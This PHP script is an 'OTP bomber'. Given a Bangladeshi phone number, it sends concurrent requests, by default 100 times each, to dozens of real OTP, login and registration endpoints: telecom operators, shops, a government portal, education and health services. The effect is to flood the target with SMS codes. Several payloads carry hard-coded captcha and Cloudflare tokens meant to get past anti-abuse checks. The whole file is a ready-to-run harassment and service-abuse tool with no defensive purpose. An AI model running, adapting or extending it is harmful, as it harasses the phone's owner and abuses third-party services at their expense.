<?php
/**
 * OTP Bomber - Sends each API request N times concurrently.
 * Usage: php otp_bomber.php?number=018xxxxxxxx&times=100
 * Or CLI: php otp_bomber.php number=018xxxxxxxx times=100
 */

header('Content-Type: application/json');

// ------------------------------------------------------------
//  CONFIGURATION
// ------------------------------------------------------------
$default_times = 100;          // Number of repetitions per API
$concurrency = 50;             // Max simultaneous cURL requests
$timeout = 5;                  // Timeout per request (seconds)
$retry_on_fail = false;        // Disable retry to keep speed, but each request is attempted once

// ------------------------------------------------------------
//  GET PARAMETERS
// ------------------------------------------------------------
$phone = $_GET['number'] ?? $_POST['number'] ?? ($argv[1] ?? null);
if (!$phone) {
    die(json_encode(['error' => 'Missing "number" parameter. Usage: ?number=018xxxxxxxx']));
}
$times = (int)($_GET['times'] ?? $_POST['times'] ?? ($argv[2] ?? $default_times));
if ($times <= 0) $times = $default_times;

// Normalize phone number
$phone_raw = preg_replace('/[^0-9]/', '', $phone);
if (substr($phone_raw, 0, 2) === '88') $phone_raw = substr($phone_raw, 2);
if (strlen($phone_raw) !== 11) {
    die(json_encode(['error' => 'Invalid BD phone number (11 digits required)']));
}
$phone_with_plus = '+88' . $phone_raw;
$full_phone = '88' . $phone_raw;

// ------------------------------------------------------------
//  API ENDPOINTS (all unique from user's list, none missed)
// ------------------------------------------------------------
$endpoints = [
    ['method'=>'POST', 'url'=>'https://waltonplaza.com.bd/api/auth/otp/create', 'payload'=>'{"auth":{"countryCode":"880","deviceUuid":"ee757830-f639-12f0-9f4d-2f972746fhg","phone":"{{phone_raw}}"},"captchaToken":"recapcha"}'],
    ['method'=>'POST', 'url'=>'https://api.apex4u.com/api/auth/login', 'payload'=>'{"phoneNumber":"{{phone_raw}}"}'],
    ['method'=>'POST', 'url'=>'https://core.easy.com.bd/api/v1/forgot-password-otp', 'payload'=>'{"device_key":"2ea97d276a980993308116baa292cec9","mobile":"{{phone_raw}}"}'],
    ['method'=>'GET',  'url'=>'https://bikroy.com/data/phone_number_login/verifications/phone_login?phone={{phone_raw}}', 'payload'=>null],
    ['method'=>'POST', 'url'=>'https://api.chardike.com/api/otp/send', 'payload'=>'{"phone":"{{phone_raw}}","otp_type":"login"}'],
    ['method'=>'POST', 'url'=>'https://mybtcl.btcl.gov.bd/api/ecare/anonym/sendOTP.json', 'payload'=>'{"phoneNbr":"{{phone_raw}}","OTPType":1.0,"userName":"","email":""}'],
    ['method'=>'POST', 'url'=>'https://8t09wa0n0a.execute-api.ap-south-1.amazonaws.com/poc/api/v1/otp/send', 'payload'=>'{"phone":"{{phone_raw}}"}'],
    ['method'=>'POST', 'url'=>'https://gateway.otithee.com/api/v1/generate-otp', 'payload'=>'{"request_type":"registration","mobile_number":"{{phone_raw}}"}'],
    ['method'=>'POST', 'url'=>'https://developer.quizgiri.xyz/api/v2.0/send-otp', 'payload'=>'{"country_code":"+88","phone":"{{phone_raw}}"}'],
    ['method'=>'POST', 'url'=>'https://new.mojaru.com/api/student/login', 'payload'=>'{"mobile_or_email":"{{phone_raw}}"}'],
    ['method'=>'POST', 'url'=>'https://appcity.grameenphone.com/proxy/v2/user/session/get-otp', 'payload'=>'{"mobileNumber":"{{phone_raw}}"}'],
    ['method'=>'POST', 'url'=>'https://api.garibookadmin.com/api/v3/user/login', 'payload'=>'{"recaptcha_token":"garibookcaptcha","mobile":"{{phone_raw}}","channel":"web"}'],
    ['method'=>'POST', 'url'=>'https://api-dynamic.bioscopelive.com/v2/auth/login?country=BD&platform=web&language=en', 'payload'=>'{"number":"{{phone_with_plus}}"}'],
    ['method'=>'GET',  'url'=>'https://www.bangladeshimatrimony.com/register/editmobileno.php?mobileNo={{phone_raw}}', 'payload'=>null],
    ['method'=>'POST', 'url'=>'https://api.upaysystem.com/dfsc/oam/app/v1/wallet-verification-init/', 'payload'=>'{"wallet_number":"{{phone_raw}}","geo_location":{"lat":23.8979093,"long":89.1356346},"referral":"","firebase_token":"e7XC0AWRR5C6rGMm6yCaZ8:APA91bHnbvs1bA_qXXb55W9GmsKmuzAUkgaR770HBH9hZCLjFV6HCejAsRGggvnD7c5dv2q_pOAdwY1peeTlzzn49cjPESTZ0NdR-bIhwe9_6of6rosH0AI","device_uuid":"c65m117a8cbf5b1851b29f8b","mno":"Robi"}'],
    ['method'=>'POST', 'url'=>'https://api-dynamic.chorki.com/v2/auth/login?country=BD&platform=web&language=en', 'payload'=>'{"number":"{{phone_with_plus}}"}'],
    ['method'=>'POST', 'url'=>'https://api.deeptoplay.com/v2/auth/login?country=BD&platform=web&language=en', 'payload'=>'{"number":"{{phone_with_plus}}"}'],
    ['method'=>'POST', 'url'=>'https://api.redx.com.bd/v1/merchant/registration/generate-registration-otp', 'payload'=>'{"phoneNumber":"{{phone_raw}}"}'],
    ['method'=>'POST', 'url'=>'https://bb-api.bohubrihi.com/public/activity/otp', 'payload'=>'{"phone":"{{phone_raw}}","intent":"login"}'],
    ['method'=>'POST', 'url'=>'https://backend.timezonebd.com/api/v1/user/otp-login', 'payload'=>'{"phone":"{{phone_raw}}"}'],
    ['method'=>'POST', 'url'=>'https://bkshopthc.grameenphone.com/api/v1/fwa/request-for-otp', 'payload'=>'{"phone":"{{phone_raw}}","language":"en","email":""}'],
    ['method'=>'POST', 'url'=>'https://api.shikho.com/public/activity/otp', 'payload'=>'{"phone":"{{phone_raw}}","intent":"ap-discount-request"}'],
    ['method'=>'POST', 'url'=>'https://edgecoursebd.com/register', 'payload'=>'[{"phone":"{{phone_raw}}"}]'],
    ['method'=>'POST', 'url'=>'https://api.ghoorilearning.com/api/auth/signup/otp?_app_platform=web&_lang=bn', 'payload'=>'{"mobile_no":"{{phone_raw}}"}'],
    ['method'=>'POST', 'url'=>'https://api.ostad.app/api/v2/user/with-otp', 'payload'=>'{"msisdn":"{{phone_raw}}"}'],
    ['method'=>'POST', 'url'=>'https://www.ieducationbd.com/api/account/check_user', 'payload'=>'{"mobile":"{{phone_raw}}"}'],
    ['method'=>'POST', 'url'=>'https://api.garibookadmin.com/api/v4/user/login', 'payload'=>'{"mobile":"+88{{phone_raw}}","recaptcha_token":"garibookcaptcha","channel":"web"}'],
    ['method'=>'POST', 'url'=>'https://www.shwapno.com/api/auth', 'payload'=>'{"phoneNumber":"+88{{phone_raw}}"}'],
    ['method'=>'POST', 'url'=>'https://api.doctime.net/api/v2/authenticate', 'payload'=>'{"country_calling_code":"88","contact_no":"{{phone_raw}}","timestamp":1777760060}'],
    ['method'=>'POST', 'url'=>'https://mbonlineapi.com/api/front/send/otp', 'payload'=>'{"CellPhone":"{{phone_raw}}","type":"login"}'],
    ['method'=>'POST', 'url'=>'https://www.robi.com.bd/en', 'payload'=>'[{"msisdn":"{{phone_raw}}"}]'],
    ['method'=>'POST', 'url'=>'https://webloginda.grameenphone.com/backend/api/v1/otp', 'payload'=>'{"msisdn":"{{phone_raw}}"}'],
    ['method'=>'POST', 'url'=>'https://frontendapi.kireibd.com/api/v2/send-login-otp', 'payload'=>'{"email":"{{phone_raw}}"}'],
    ['method'=>'GET',  'url'=>'https://api.karigoripathsala.com/api/get-otp?phone={{phone_raw}}', 'payload'=>null],
    ['method'=>'POST', 'url'=>'https://api.binge.buzz/api/v4/auth/otp/send', 'payload'=>'{"phone":"+88{{phone_raw}}"}'],
    ['method'=>'POST', 'url'=>'https://host03pet.nexopet.com/api/v1.0/users/send-otp', 'payload'=>'{"phone":"{{phone_raw}}"}'],
    ['method'=>'POST', 'url'=>'https://api.v2.medico.bio/patient/passwordless-login', 'payload'=>'{"phoneNumber":"{{phone_raw}}","deviceId":"{{phone_raw}}","channel":"web","userType":"patient","type":"newUser"}'],
    ['method'=>'POST', 'url'=>'https://www.practiceclub.net/register', 'payload'=>'{"_token":"JIxET3bBSKUbbUvS0FxcEaMJr0IkXp2KYPsAsoKZ","contact_no":"{{phone_raw}}"}'],
    ['method'=>'POST', 'url'=>'https://dev.api.relaxy.com.bd/api/v1/otp/send', 'payload'=>'{"phoneNumber":"+88{{phone_raw}}","appSignature":"your_app_signature"}'],
    ['method'=>'POST', 'url'=>'https://epharma.com.bd/authentication/send-otp', 'payload'=>'{"number":"+88{{phone_raw}}","recaptcha_token":"0cAFcWeA4k2NiVbnurktP7fw6znVu--bAdr9aZl_3jujF8TioghwxDvWKORN_UGXEOqYE0JqrxYgMAaQqDmFvwfYO-Mk5Y0rpPHRSCfXileu5kxtrsrvRF6cOyEjnxxtlOnRoecCdps3ofvb-XkdeeGqpBjhzTVe0mubnkRIPYoo_V6HRE5ias_qPqddVhfjgVQW-CZmwgEE8zUZGf4NKenZUery3aSBYT1Nf_kk4QpXr1bT_P9TLctw98SK9sU5sxble4hpvpC9XpyFuWShtpGvOKppptAbP4UZ1B2Ao_UCHFSaA8zPJlD7iNa_r4fmH9tPZ9-1arDoE6PVeeG27HAWwZpEds4GDk3ZTSd33uGOkuzGLAbpKTGaEa-eBcQOBQLg7yoyK1qxvpK0wN6z9JHcXfpWQp7d9Cc46jZkn8G57j7yzavZsnuLvl98UDTU68dmvIOMEF6j1b6w6DwHZVdtUj8H3Z4homFgE4wFWxrFSLEbSeAf0BFa_ExGcaAGsGIHxdXeHdaFBiHNgNfIc45MqLk4MowBhVRu7LP-xAhZ2ocN_Wvv2y2xQV4jfTCCjX72bgGr6bwm69X42x0HrjVoDwjdWozlG4Vm5GeSSzTSSBvBaPwolQ80jCLCia2FlQrTq_jLCeqXRM07ZxAdAwRAwpfFuG7PlBDYLMLgHAEVoQPvtIN8AT68OE_WGEGWZpDAsVKhNtMihWPFE0ByERUm2vAkTW-FU_f2rx5KaoGLh5zPDZMQ9TFsk09ibLcDg910VdxiXiP9pVGMiNX-7Oc6vxqyaNVUevJ0xpXyAqOmwyxziji8YtS_gMkGvMf59J_qxYqoR2fxh2rCMgkITSa8mzwDIC9eVYGdZer-6kOmpygb3iWvXI9cbQLlo7Jn4q1r8XnUV92meLMwoy55Eb487jff947WTgWUztozN9SvjB9qqy5h9GuTTPEfT91tpY5SU7rJZYtvMJJkytQMiT8JsXSjjcYCLcmcVM8hRseXIZpBiHGJ02eTTNHf80QbtCqlPWJADORlW3p2Pk-4-NNcEdylJmIVDwsOGHjoNxtBLTh6AjNvvaowTHHEmdgVIAaVlf2CoFJvHPe3XzPls2kDi4BHyKYk82jTqR8KI1LvV-h4MffUaZHzSLTzxQlwx2U4GnMh8Jo6VnJujXQC7_kn7LRgqUDoGHZtdbImsOjXMlEkBoeltBHlECCC3dZrnuEHuqaGQFtZATJfemw0hVn-naBflCBFFiLFBY2pCZHJndQrUSw_9kCqgmBImHlQDN1mK-aqzoO2JgBA4alPFKPrpfUu_vLKOiJolv0hORyPXhCY0k1pyIV_IQtNHcFy34g1eRGEWuiAW3sQzCq6vIMbDDaC0zZiscgj5ejxJqEhhR8PARVqCaqn-aEh7uk7AcDF3wudz4pCp8Lp-pdEK3obOfhdxmEf4iz0eO9ZDu2vNnV5tu9m7pg9YJ5-b1lVglQDy8gGfelLXVeyC-vl-oBpkyWJyBUxEcRAMJktnmtjXH2Akv1mJeXcRFLwTz-ohkbqb1e3U52MMDBikT20Rd1we7Z_613qYOFKYGdREx1d_kHnUnAEnc25NXgVpWRQRGoXHdfAyph5tgYQsQBhpZRw5IytLEYrlLBdyawYh9KKI3hGCUG_C2pLbhMPIM7salPTTnxiOr2nFiZEMCvrjxLtY5pQ_m1ayGGCnkyu5xQ4H3gZ7pvReyaWg30mG7v2i2E-7V9QrkwIlgeGga2rW6wFChalICHuuStj1uLcU5NO_uLg0vbmGLUpsOoQiGbDXe3E-bFqYpTmqTsh_7MBRd32sydnYhRY2Aot_LmFtztzs5_FxXa4qFpfDlqq5GBS58wFiOCvXngf-kNLGD8raVU4qpq-_y4ZkCiw9XME2LoPt0NQyMo1PES0DE9pqbRibg2uVXcKqbK4ngh04uKN_1Fh9HcZOQ2V76bIS-7OHqSlebsQHczMSrrvcOGIOk8oyGN-mzz7K9zD9sespdGm-BDvZpziDPAEQF-lWpIasWeqmlB7jIWiFzjBxj9DLuYNYt0A8qrw4_lL0UIIuKV96jBkxzb80xx6aCtB6M5do7dp7LpODIwQF-ZUdVAaTJHc7HtIikC9TK8fgvzEE9-Edz7Aetp741DHSvlmIJBsALJMgKa7bnoF4IRjbsBHivZwK4_mzRviHLmqfokzWbHhwCASJDw_cJzmG53RcPMsi0Cf8WBANjNT5-LYiELI9U7TjPw6T34oYzlUxyzRH02qTIzcuh3ZA_SG6L3LWcErgPsCL1a_UEzGDH48mzZx7EXYpWn2_OANLwUpy9_Ms9jiOBzOshiYfxbymvEx7oz3J-zN0egyEhhv-_ZWGc0mZPK-BBJEseKSzx3DPw3T4wIKfZdJ2C4MJcri8cJWJyWIE4SBljmqvsXoLXzbkqBxMBeP_IIM2YVLPD3ls_J1xU4L4-nlEyeT0PzywxU6w9C_u6Lda5MPXlc3Yywx-sPnzSmRCaOWWE8x6OyBUsyp0bTvp3CCprWXio-8L6Ow","recaptcha_action":"otp_send"}'],
    ['method'=>'POST', 'url'=>'https://newprod.api-care-box.click:444/api/user/register/?version=otp', 'payload'=>'{"Name":"MD Hasan","Phone":"+88{{phone_raw}}","token":"0cAFcWeA6e2L6W9hSYyyrDV405F-UimyroN-w1CPP47Z_-elrIaErha4aZQDXM7LfBcId23qxV4Eklkv2XAF7qAU03mEAOkf4Kn_RtjBL5Eyy_Q11wrGurCyROTcYvIR3YR6XatPF3605_JwPPt-WLN6yjx5IHCTEqXanxVr6M2jDzBNbkl0_AazNNcifWJSye-i7F4uttVqUB4NixWs7CD-LLylTOStM0X1gMyiUvp6zcmnmBYQkLBc2C3JfP7fq7JDnHhBAu-d1WHKVTZO13KhFJVltA2XAaf5IBA99Bho2ZFKrSomPr1aeS_XBKMZJHSaWCqmIJuNmSNQ1g3v5eJs62Hy1yvkCRcE8w79_eo9F06IPqmUb0LaQFA9LvMSzqCY-Z8Py_2NxrwjL2zIL9rw4T7ViueRj6tTKe1sn9UNXy3aJ5BYMBFC7hUjAi3MvVxl862gGaWKfLgwWolA3wvX1aMz7w-KXKGFxFae3QLhwH-MyzqoPc9gYzODBdAZKXViiN5Tql8tChgKqcoqTS_vsPZbjALf8AaHwxgj9sAG-pm8WJfsAvfT3gBY29sZ9t9C6QGr_745g1YzMN3FZ2mkWD07DR5U3bkMm6bM1sCk3KJl4b1XaG0yNzQl3yBh-qN-UC_EfRxOP6dHiqpfPrY2pmyTjGgTaoXKx1qmOdGmHbJNAZsBU2jkxbt0OW6-IV5bQNDJ899FTXUFUN6Tlm22IQxU9g3pa_aU2eFoHFWnxKuMP1Bzx5FWz4W92h97mKXlUdgniW9YJGH2kE39qJH2TKxm7CHJlcuPhehAKkPPviP-u9GeCS6ywctYCwDQQCY-6cxDG1RAgFF8FBHP8jsHamrIpo5P5IuPW6zR5_1zDPuHjw2PvDXMS2nKGqrMp_qUOPZj_JPOm2Usm7yMROUr5rySjsI4eYApCbWMMIgGGw7L-VvQ77fr8qoVGQFwXbNDFFfRPX0REmPhVlxmuvfQH7QIXbY42l4rjlClT4nlf0k_fBZwlZethzduxEq5xtzrzG0MJlwRaKMH2E5U5XL5yUyRwxdBbrdDBXJ8BHdemWrG6NOgoR5ZGna7UKpAjZ-qSEYGrz4ApH54gNUqjDYwAQ6fUwOPvIRTLGcktzG29uuWet-TgMveC927gyxu8YuSLeJWNWLm0WyBhQZSigCvieOQS98AULda5oOC72aoOd8wyy_r8aQatjrimOZgWlBEXFMnML7dwFn6JOcyLKWYNCWjaYrRegkyYhR34wsx3lZelaVFJXevEM2baR_mTuPjz6zo-Vem3T2rB4MtoZfuJQx149lf4W7VEM9sJ5k1JXvNYeb4tgFcRBqnCvrHa2lTFl074b5IbWte9Q48bAQMqzQUHe8BJ05qDFsdsPFDF8Hxq3r7t_pbZiU_vHi8SroTHBgy9oKRuPO56EN906jEy8bN-2AV3qrgNw3SWMl65ejpiPe6lLE3QCCM8HPvmow_imjGkNqrRP6Bauvg2QeZTxJe1m-XK5-TD7Ye4AogRiP3heqqwHqUtT2HJRvY-qTQr9gTf2y3zltKel8oyhwM-iN6TTVxHpNNF0hx-1DeUQuhiQc-Xr43J1jXtRa40E_MihUPpXhlf52djJNjYWbnuUvVNXA7RiWcqtHfBtEM-tNhTLvpcBEvwf4E__wvzvCAURLHCnb47Ec2dyD_YKRPcPGP1yn_gYoIdpjXQjRKFBjXl5NLHZYvpAzst2gnb67dIJSc4_a1GgqaMwZrRd3vLy26a1vLkJlgS-R7QSJ7WFjDIUMeYAWdnELGPMq09wvLBuJpxb4d4cSW4uWQiamK81fDAnuNqK2Nfai3O9xEoV0OMfkN5djjFuVxP75r-y6CvCx82qAILjZ1VvhXeKE3x5JqcnHtmgr8rmMhtpStgDR46NjBUCBxU7MpW609f9IECRVG1uhltWZCwLiO-3nmqNrsJl3_croLeW0DCcmBczHZeGEXjfHQJUcwlcJfJt3i0H3EOuKvrRmH85J97oaLm0L2EReBGQPtmFSHGSFB7HHmoGI3WJ2Wzs0ZASsccNX6sG-Qc6GEkYbH8YEoOwhhDDzR96yqEspOlxzr3VGlo-OEX3PNZP91A4ZIKgm1JCeWozVNdq0_3P2AWWH9dKz5l_V9KUTVKLo_Mqn1YWsz7kN3cdgam7aGmaOlMUfrMGUaVT0l7pJoJvTL4I94bfchHL-QBH4Y4DGFxNB7ldb5-8LMzCP5Hcc42wes7kfie0QpkuoOhnXyzLmOo9BtjDibSPjXylYM1TUwdLt3WOChFQoRUr1zeJhRtr4w66_cQCCNbWoezg3LiGN5jFkeNgrofc2sQvJqDCPSFBQr10Uu--4gxiYp4Z9qnzgQfffVcF3H1n9D_0aLkRu_ciyEzdCWsmo6N1joLt1yF7KGZ52Vrv-L1gwgB8OVs"}'],
    ['method'=>'POST', 'url'=>'https://apiv1.bdtickets.com/api/v1/auth/otp/send', 'payload'=>'{"phone":"+88{{phone_raw}}"}'],
    ['method'=>'POST', 'url'=>'https://api.busbd.com.bd/api/access-code', 'payload'=>'{"phone":"+88{{phone_raw}}"}'],
    ['method'=>'POST', 'url'=>'https://api.retail.jatri.co/auth/api/v1/send-otp', 'payload'=>'{"phone":"{{phone_raw}}","purpose":"USER_LOGIN","deviceType":"WEB","cloudFlareToken":"0.nyW77dtMv_V7iYtpdKhh44-0ronPOgkZySdaruG7cNKBrfOpsxPTz7WTs4e6emE6sE-cPtEgVCjTuqWodAuR66y6WKiVxGOHI5KWvy6TfhbA8X99MMZzQz1oRf-FVnjdkGJrgkB-5d644-8HhgTLYjkb09sl2IUPyTD1JthrqVjxz2-tUP2MdW1Zq00PZKPwarFVp7pFMXmyu2QkgwdvLYhmQOM-NUK4Hvwq6E63U17aMFvFU1VDsYh8jXcpnsbmRl7ct_cKZZ2dZbAyQWdZcU8TC9Jzli7krKGtD82Nktr1QmkjKVKeNtgRZAa8IKGCgSCVsU1GqxAPIOXD2wcoTbAqmUJtfecoXH4efP0FTg7gr8CIFzzb58ezfzD8h0XuZsuzoDfy9ZRRWByCSNRUddAb1VsuMcrjil-jJ46Q3geZtjXMm4FJe-HrK1oETV450FJ5K5a58nTML5y69N4mJ3G3g06-yyXDLLfRPDRaGA1W3lfmKHpNf6icWZsfokP_QhuO3IGEfAobdk_V4LBu7LIwF0_IBo1JVHJsTa3dsnBMuNVsmSMzlOvFs69q9OXiqP2u4qJjwCaXVlp8AvLpzd-kyEtP5SbuNXaUbtbJVhImB6BTmSLAuhsIGirPJjMXJvnRSX3CostIC_1PizO6Ck7nlVpzjAlGHTa8gTy7krpNBF6P78bN7wO6eRCM6kGZFfBU3sv6nSB96yXr-rtlBREavVhTHl76Qioa9V2rYVmmeEb4VSYJexXM9zgqHWY8GPzQoMRrasaGb5x1_5_CufwBRZaJbWAlqS6shZ6dhNQiuRIO\n\n3hIYBvXYpXEI8XSuxm5l7IIg0HyyYSHhM99P0-B6ubyvk1kzMy2nvbUrampkb_B1RVP2AfoGnF86Jw-lt_KPGBiCO1zUfXat4slFB0HxKMBI40eJ4Z15-MXgofUP7Est3zFDrrACpq2vWIsgAJETdQ636YiCAg8UvUVPYw.qR0KO6WfzqY7ZwDrZj67_Q.d3def0b44ab766c7f9d0290014f5c6e378996165f983460860563801a084fe26"}'],
];

// Remove duplicates by URL (keep first occurrence)
$unique = [];
foreach ($endpoints as $ep) {
    if (!isset($unique[$ep['url']])) {
        $unique[$ep['url']] = $ep;
    }
}
$endpoints = array_values($unique);

// ------------------------------------------------------------
//  HELPER: Replace placeholders in URL/payload
// ------------------------------------------------------------
function inject($text, $phone_raw, $phone_with_plus, $full_phone) {
    if (!$text) return null;
    $text = str_replace('{{phone_raw}}', $phone_raw, $text);
    $text = str_replace('{{phone_with_plus}}', $phone_with_plus, $text);
    $text = str_replace('{{full_phone}}', $full_phone, $text);
    $text = str_replace('{{phone}}', $phone_raw, $text);
    return $text;
}

// ------------------------------------------------------------
//  FUNCTION: Send many requests concurrently (with limit)
// ------------------------------------------------------------
function sendRequestsBulk($requests, $concurrency, $timeout) {
    $total = count($requests);
    $success = 0;
    $offset = 0;

    while ($offset < $total) {
        $batch = array_slice($requests, $offset, $concurrency);
        $multi = curl_multi_init();
        $handles = [];

        foreach ($batch as $i => $req) {
            $ch = curl_init();
            curl_setopt($ch, CURLOPT_URL, $req['url']);
            curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
            curl_setopt($ch, CURLOPT_TIMEOUT, $timeout);
            curl_setopt($ch, CURLOPT_HEADER, false);
            curl_setopt($ch, CURLOPT_USERAGENT, 'Mozilla/5.0');
            curl_setopt($ch, CURLOPT_HTTPHEADER, ['Accept: application/json', 'Content-Type: application/json']);
            if ($req['method'] === 'POST' && $req['payload']) {
                curl_setopt($ch, CURLOPT_POST, true);
                curl_setopt($ch, CURLOPT_POSTFIELDS, $req['payload']);
            } elseif ($req['method'] === 'GET') {
                curl_setopt($ch, CURLOPT_HTTPGET, true);
            }
            curl_multi_add_handle($multi, $ch);
            $handles[$i] = $ch;
        }

        // Execute batch
        $running = null;
        do {
            curl_multi_exec($multi, $running);
            curl_multi_select($multi);
        } while ($running > 0);

        // Collect results
        foreach ($handles as $ch) {
            $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
            if ($httpCode >= 200 && $httpCode < 300) {
                $success++;
            }
            curl_multi_remove_handle($multi, $ch);
            curl_close($ch);
        }
        curl_multi_close($multi);

        $offset += $concurrency;
    }
    return $success;
}

// ------------------------------------------------------------
//  BUILD ALL REQUESTS (each endpoint * $times)
// ------------------------------------------------------------
$all_requests = [];
foreach ($endpoints as $ep) {
    for ($i = 0; $i < $times; $i++) {
        $url = inject($ep['url'], $phone_raw, $phone_with_plus, $full_phone);
        $payload = inject($ep['payload'], $phone_raw, $phone_with_plus, $full_phone);
        $all_requests[] = [
            'method'  => $ep['method'],
            'url'     => $url,
            'payload' => $payload
        ];
    }
}

$total_requests = count($all_requests);
echo json_encode([
    'status' => 'running',
    'target' => $phone_raw,
    'total_requests' => $total_requests,
    'message' => "Sending each API $times times. This may take a while..."
]) . "\n";
flush();

// Send all requests with concurrency limit
$start = microtime(true);
$success_count = sendRequestsBulk($all_requests, $concurrency, $timeout);
$duration = round(microtime(true) - $start, 2);

// Final output: only success count
echo json_encode([
    'success' => $success_count,
    'total' => $total_requests,
    'failed' => $total_requests - $success_count,
    'duration_sec' => $duration
], JSON_PRETTY_PRINT);